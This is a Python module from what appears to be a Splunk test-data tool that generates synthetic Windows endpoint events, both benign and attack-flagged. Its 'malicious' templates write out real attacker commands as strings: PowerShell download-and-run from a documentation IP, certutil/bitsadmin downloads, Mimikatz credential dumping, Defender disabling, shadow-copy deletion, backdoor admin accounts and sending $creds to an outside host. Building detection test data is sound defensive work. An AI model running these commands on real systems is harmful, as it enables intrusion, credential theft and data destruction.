"""
Endpoint Event Generator
========================
Generates Windows endpoint events: process creation (4688), service installs
(7045), PowerShell script block logging (4104), and scheduled task events.
"""

import random
from datetime import datetime
from typing import Any, Dict, List, Optional

from splunkforge.generators.base_generator import BaseEventGenerator, SecurityEvent
from splunkforge.utils import (
    random_hostname,
    random_username,
    random_win_path,
    random_base64_payload,
    random_process,
    random_process_id,
    windows_event_time,
    now_utc,
    WindowsEventIDs,
)


# Suspicious command-line arguments frequently seen in attacks
_SUSPICIOUS_CMDLINES = [
    "powershell.exe -NonI -W Hidden -Enc {b64}",
    "powershell.exe -exec bypass -nop -c IEX(New-Object Net.WebClient).DownloadString('http://{ip}/payload.ps1')",
    "cmd.exe /c whoami",
    "cmd.exe /c net user /domain",
    "cmd.exe /c systeminfo",
    "cmd.exe /c tasklist /v",
    "cmd.exe /c net localgroup administrators",
    "cmd.exe /c ipconfig /all",
    "cmd.exe /c arp -a",
    "wmic.exe process call create 'cmd.exe /c {cmd}'",
    "reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Update /t REG_SZ /d {path}",
    "schtasks.exe /create /tn WindowsUpdate /tr {path} /sc ONLOGON /ru SYSTEM",
    "net.exe user hacker P@ssw0rd123 /add",
    "net.exe localgroup administrators hacker /add",
    "certutil.exe -urlcache -split -f http://{ip}/file.exe C:\\Temp\\file.exe",
    "bitsadmin.exe /transfer job http://{ip}/update.exe C:\\Temp\\update.exe",
    "sc.exe create svc_malware binpath= C:\\Temp\\malware.exe start= auto",
    "vssadmin.exe delete shadows /all /quiet",
    "bcdedit.exe /set {{default}} recoveryenabled No",
    "wbadmin.exe delete catalog -quiet",
]

_LEGIT_CMDLINES = [
    "C:\\Windows\\System32\\svchost.exe -k netsvcs",
    "C:\\Windows\\System32\\taskhostw.exe",
    "C:\\Windows\\explorer.exe",
    "C:\\Program Files\\Windows Defender\\MsMpEng.exe",
    "C:\\Windows\\System32\\spoolsv.exe",
    'C:\\Windows\\System32\\SearchIndexer.exe /Embedding',
]


class EndpointEventGenerator(BaseEventGenerator):
    """
    Generator for Windows endpoint telemetry events.

    Covers process creation (EID 4688), service installation (EID 7045),
    PowerShell script block logging (EID 4104), and scheduled task events.
    """

    def generate_event(
        self,
        timestamp: Optional[datetime] = None,
        event_id: Optional[int] = None,
        malicious: bool = False,
        **kwargs: Any,
    ) -> SecurityEvent:
        """
        Generate an endpoint event dispatching on event_id.

        Args:
            timestamp: Event timestamp.
            event_id: Windows Event ID.
            malicious: Mark event as part of an attack.

        Returns:
            SecurityEvent.
        """
        eid = event_id or random.choice([
            WindowsEventIDs.PROCESS_CREATE,
            WindowsEventIDs.PROCESS_CREATE,
            WindowsEventIDs.SERVICE_INSTALLED,
            WindowsEventIDs.TASK_CREATED,
        ])
        if eid == WindowsEventIDs.PROCESS_CREATE:
            return self.generate_process_create(timestamp=timestamp, malicious=malicious, **kwargs)
        elif eid == WindowsEventIDs.SERVICE_INSTALLED:
            return self.generate_service_install(timestamp=timestamp, malicious=malicious, **kwargs)
        elif eid == WindowsEventIDs.POWERSHELL_SCRIPT_BLOCK:
            return self.generate_powershell(timestamp=timestamp, malicious=malicious, **kwargs)
        elif eid in (WindowsEventIDs.TASK_CREATED, WindowsEventIDs.TASK_MODIFIED):
            return self.generate_scheduled_task(timestamp=timestamp, malicious=malicious, **kwargs)
        return self.generate_process_create(timestamp=timestamp, malicious=malicious, **kwargs)

    def generate_benign(self, timestamp: Optional[datetime] = None) -> SecurityEvent:
        """Generate a normal system process creation event."""
        return self.generate_process_create(timestamp=timestamp, malicious=False)

    def generate_process_create(
        self,
        timestamp: Optional[datetime] = None,
        process_name: Optional[str] = None,
        parent_process: Optional[str] = None,
        command_line: Optional[str] = None,
        user: Optional[str] = None,
        host: Optional[str] = None,
        malicious: bool = False,
        **kwargs: Any,
    ) -> SecurityEvent:
        """
        Generate a Windows process creation event (Event ID 4688).

        Args:
            timestamp: Event timestamp.
            process_name: Name of the created process.
            parent_process: Parent process name.
            command_line: Full command line string.
            user: User context for the process.
            host: Host computer name.
            malicious: Flag as malicious.

        Returns:
            SecurityEvent with WinEventLog:Security sourcetype.
        """
        ts = timestamp or now_utc()
        proc = process_name or random_process(suspicious=malicious)
        parent = parent_process or random_process(suspicious=False)
        computer = host or random_hostname()
        usr = user or random_username()

        if command_line is None:
            if malicious:
                template = random.choice(_SUSPICIOUS_CMDLINES)
                cmd = template.format(
                    b64=random_base64_payload(),
                    ip="198.51.100." + str(random.randint(1, 254)),
                    path=random_win_path() + "\\" + proc,
                    cmd="whoami",
                )
            else:
                cmd = random.choice(_LEGIT_CMDLINES)
        else:
            cmd = command_line

        data: Dict[str, Any] = {
            "EventCode": WindowsEventIDs.PROCESS_CREATE,
            "EventID": WindowsEventIDs.PROCESS_CREATE,
            "Type": "Security",
            "ComputerName": computer,
            "SubjectUserName": usr,
            "SubjectDomainName": "CORP",
            "NewProcessName": f"C:\\Windows\\System32\\{proc}" if not "\\" in proc else proc,
            "NewProcessId": hex(random_process_id()),
            "ProcessId": hex(random_process_id()),
            "ParentProcessName": f"C:\\Windows\\System32\\{parent}",
            "CommandLine": cmd,
            "TokenElevationType": random.choice(["%%1936", "%%1937", "%%1938"]),
            "MandatoryLabel": "S-1-16-12288",
            "EventTime": windows_event_time(ts),
        }

        severity = "high" if malicious else "informational"
        return SecurityEvent(
            data=data,
            sourcetype="WinEventLog:Security",
            host=computer,
            index=self.default_index,
            timestamp=ts,
            severity=severity,
            malicious=malicious,
        )

    def generate_service_install(
        self,
        timestamp: Optional[datetime] = None,
        service_name: Optional[str] = None,
        service_path: Optional[str] = None,
        malicious: bool = False,
        **kwargs: Any,
    ) -> SecurityEvent:
        """
        Generate a service installation event (Event ID 7045).

        Args:
            timestamp: Event timestamp.
            service_name: Name of the installed service.
            service_path: Binary path of the service.
            malicious: Flag as malicious.

        Returns:
            SecurityEvent with WinEventLog:System sourcetype.
        """
        ts = timestamp or now_utc()
        computer = random_hostname()

        if malicious:
            svc_name = service_name or random.choice([
                "WindowsUpdate", "SvcHost32", "MicrosoftUpdate",
                "WinDefend32", "svc_malware", "RemoteAccess",
            ])
            svc_path = service_path or f"C:\\Temp\\{svc_name}.exe"
            start_type = "demand start"
        else:
            svc_name = service_name or f"svc_{random.randint(100, 999)}"
            svc_path = service_path or f"C:\\Program Files\\{svc_name}\\{svc_name}.exe"
            start_type = random.choice(["auto start", "demand start", "disabled"])

        data: Dict[str, Any] = {
            "EventCode": WindowsEventIDs.SERVICE_INSTALLED,
            "EventID": WindowsEventIDs.SERVICE_INSTALLED,
            "Type": "System",
            "ComputerName": computer,
            "ServiceName": svc_name,
            "ImagePath": svc_path,
            "ServiceType": "user mode service" if not malicious else "kernel mode driver",
            "StartType": start_type,
            "AccountName": "LocalSystem" if not malicious else random_username(),
            "EventTime": windows_event_time(ts),
        }

        return SecurityEvent(
            data=data,
            sourcetype="WinEventLog:System",
            host=computer,
            index=self.default_index,
            timestamp=ts,
            severity="high" if malicious else "low",
            malicious=malicious,
        )

    def generate_powershell(
        self,
        timestamp: Optional[datetime] = None,
        script_block: Optional[str] = None,
        encoded: bool = False,
        malicious: bool = False,
        **kwargs: Any,
    ) -> SecurityEvent:
        """
        Generate a PowerShell script block logging event (Event ID 4104).

        Args:
            timestamp: Event timestamp.
            script_block: PowerShell script content.
            encoded: If True, simulate encoded command execution.
            malicious: Flag as malicious.

        Returns:
            SecurityEvent with WinEventLog:PowerShell sourcetype.
        """
        ts = timestamp or now_utc()
        computer = random_hostname()
        user = random_username()

        malicious_scripts = [
            f"IEX(New-Object Net.WebClient).DownloadString('http://198.51.100.{random.randint(1,254)}/payload.ps1')",
            "Invoke-Mimikatz -Command '\"sekurlsa::logonpasswords\"'",
            f"[System.Convert]::FromBase64String('{random_base64_payload(40, 120)}')",
            "Set-MpPreference -DisableRealtimeMonitoring $true",
            "Add-MpPreference -ExclusionPath 'C:\\Temp'",
            "Stop-Service -Name WinDefend -Force",
            "Get-ADUser -Filter * -Properties * | Export-Csv users.csv",
            f"Invoke-WebRequest -Uri 'http://198.51.100.{random.randint(1,254)}/data' -Method POST -Body $creds",
        ]

        benign_scripts = [
            "Get-Service | Where-Object {$_.Status -eq 'Running'}",
            "Get-Process | Sort-Object CPU -Descending | Select-Object -First 10",
            "Get-EventLog -LogName System -Newest 100",
            "$ErrorActionPreference = 'SilentlyContinue'",
        ]

        if script_block is None:
            script_block = random.choice(malicious_scripts if malicious else benign_scripts)

        data: Dict[str, Any] = {
            "EventCode": WindowsEventIDs.POWERSHELL_SCRIPT_BLOCK,
            "EventID": WindowsEventIDs.POWERSHELL_SCRIPT_BLOCK,
            "Type": "PowerShell",
            "ComputerName": computer,
            "UserID": f"S-1-5-21-{random.randint(1000000000, 9999999999)}-{random.randint(1000, 9999)}",
            "ScriptBlockText": script_block,
            "Path": "",
            "ScriptBlockId": f"{{{random.randint(10000000, 99999999)}-{random.randint(1000, 9999)}-{random.randint(1000, 9999)}-{random.randint(1000, 9999)}-{random.randint(100000000000, 999999999999)}}}",
            "RunAsUser": user,
            "EventTime": windows_event_time(ts),
            "encoded_command": encoded,
        }

        if encoded:
            data["EncodedCommand"] = random_base64_payload(50, 150)

        severity = "critical" if malicious else "informational"
        return SecurityEvent(
            data=data,
            sourcetype="WinEventLog:PowerShell",
            host=computer,
            index=self.default_index,
            timestamp=ts,
            severity=severity,
            malicious=malicious,
        )

    def generate_scheduled_task(
        self,
        timestamp: Optional[datetime] = None,
        task_name: Optional[str] = None,
        task_action: Optional[str] = None,
        malicious: bool = False,
        **kwargs: Any,
    ) -> SecurityEvent:
        """
        Generate a scheduled task creation event (Event ID 4698).

        Args:
            timestamp: Event timestamp.
            task_name: Name of the scheduled task.
            task_action: Command the task runs.
            malicious: Flag as malicious.

        Returns:
            SecurityEvent with WinEventLog:Security sourcetype.
        """
        ts = timestamp or now_utc()
        computer = random_hostname()
        user = random_username()

        if malicious:
            tname = task_name or random.choice([
                "\\Microsoft\\Windows\\WindowsUpdate\\Scheduled Start",
                "\\WindowsUpdate",
                "\\SysMonitor",
                "\\Microsoft\\Windows\\Shell\\FamilySafety",
            ])
            tactile = task_action or f"C:\\Temp\\{random_process(suspicious=True)}"
            trigger = "At logon"
        else:
            tname = task_name or f"\\Microsoft\\Windows\\{random.choice(['Defrag','Diagnosis','MUI','NetTrace'])}\\Task{random.randint(1,10)}"
            tactile = task_action or f"C:\\Windows\\System32\\{random_process()}"
            trigger = random.choice(["Daily", "Weekly", "At startup", "On idle"])

        data: Dict[str, Any] = {
            "EventCode": WindowsEventIDs.TASK_CREATED,
            "EventID": WindowsEventIDs.TASK_CREATED,
            "Type": "Security",
            "ComputerName": computer,
            "SubjectUserName": user,
            "TaskName": tname,
            "TaskContent": f'<Actions><Exec><Command>{tactile}</Command></Exec></Actions>',
            "Trigger": trigger,
            "RunAs": "SYSTEM" if malicious else user,
            "EventTime": windows_event_time(ts),
        }

        return SecurityEvent(
            data=data,
            sourcetype="WinEventLog:Security",
            host=computer,
            index=self.default_index,
            timestamp=ts,
            severity="high" if malicious else "informational",
            malicious=malicious,
        )

    def generate_post_exploitation_sequence(
        self,
        host: str,
        user: str,
        start_time: Optional[datetime] = None,
    ) -> List[SecurityEvent]:
        """
        Generate a realistic post-exploitation command sequence.

        Simulates attacker running discovery commands after gaining access:
        whoami, net user, systeminfo, ipconfig, arp, net localgroup.

        Args:
            host: Compromised host name.
            user: Compromised user context.
            start_time: Start time for the sequence.

        Returns:
            List of SecurityEvents representing post-exploitation activity.
        """
        if start_time is None:
            start_time = now_utc()

        from datetime import timedelta
        commands = [
            ("cmd.exe", "cmd.exe /c whoami"),
            ("cmd.exe", "cmd.exe /c whoami /groups"),
            ("cmd.exe", "cmd.exe /c net user /domain"),
            ("cmd.exe", "cmd.exe /c net localgroup administrators"),
            ("cmd.exe", "cmd.exe /c systeminfo"),
            ("cmd.exe", "cmd.exe /c ipconfig /all"),
            ("cmd.exe", "cmd.exe /c arp -a"),
            ("cmd.exe", "cmd.exe /c netstat -ano"),
            ("cmd.exe", "cmd.exe /c tasklist /v"),
        ]

        events: List[SecurityEvent] = []
        ts = start_time
        for proc, cmd in commands:
            ts = ts + timedelta(seconds=random.uniform(5, 60))
            events.append(self.generate_process_create(
                timestamp=ts,
                process_name=proc,
                command_line=cmd,
                user=user,
                host=host,
                malicious=True,
            ))
        return events
